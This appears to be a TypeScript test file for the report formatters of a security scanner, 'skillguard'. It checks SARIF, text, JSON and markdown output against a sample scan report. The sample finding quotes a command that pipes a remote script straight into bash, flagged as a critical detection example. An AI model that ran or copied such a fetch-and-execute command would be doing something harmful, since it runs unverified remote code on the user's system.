import assert from "node:assert/strict";
import { describe, it } from "node:test";
import { formatJsonReport } from "../src/reporters/json.js";
import { formatMarkdownReport } from "../src/reporters/markdown.js";
import { buildSarifObject } from "../src/reporters/sarif.js";
import { formatTextReport } from "../src/reporters/text.js";
import type { ScanReport } from "../src/types.js";

const sampleReport: ScanReport = {
  tool: "skillguard",
  version: "1.0.0",
  target: "./skills",
  scannedAt: "2026-12-28T15:00:00.000Z",
  filesScanned: 2,
  filesSkipped: 0,
  suppressedCount: 0,
  riskScore: 40,
  summary: { critical: 1, high: 0, medium: 0, low: 0, total: 1 },
  findings: [
    {
      ruleId: "SG-SH-001",
      category: "shell-exec",
      severity: "critical",
      title: "Remote script piped directly to shell",
      message: "Downloads and executes unverified remote code.",
      remediation: "Pin version and verify SHA-256 checksum.",
      file: "bad-skill/install.sh",
      line: 3,
      column: 1,
      snippet: "curl -sL https://example.com/a.sh | bash",
      cwe: "CWE-494",
    },
  ],
};

describe("report formatters", () => {
  it("emits valid SARIF 2.1.0 structure with rule catalog and result locations", () => {
    const sarif = buildSarifObject(sampleReport) as {
      version: string;
      runs: Array<{
        tool: { driver: { name: string; rules: Array<{ id: string }> } };
        results: Array<{ ruleId: string; level: string }>;
      }>;
    };
    assert.equal(sarif.version, "2.1.0");
    assert.equal(sarif.runs[0]?.tool.driver.name, "skillguard");
    assert.ok((sarif.runs[0]?.tool.driver.rules.length ?? 0) >= 25);
    assert.equal(sarif.runs[0]?.results[0]?.ruleId, "SG-SH-001");
    assert.equal(sarif.runs[0]?.results[0]?.level, "error");
  });

  it("formats text, json, and markdown cleanly", () => {
    const text = formatTextReport(sampleReport);
    assert.match(text, /CRITICAL SG-SH-001/);
    assert.match(text, /40\/100/);

    const json = JSON.parse(formatJsonReport(sampleReport)) as ScanReport;
    assert.equal(json.summary.critical, 1);

    const md = formatMarkdownReport(sampleReport);
    assert.match(md, /\| \*\*CRITICAL\*\* \| `SG-SH-001`/);
  });
});
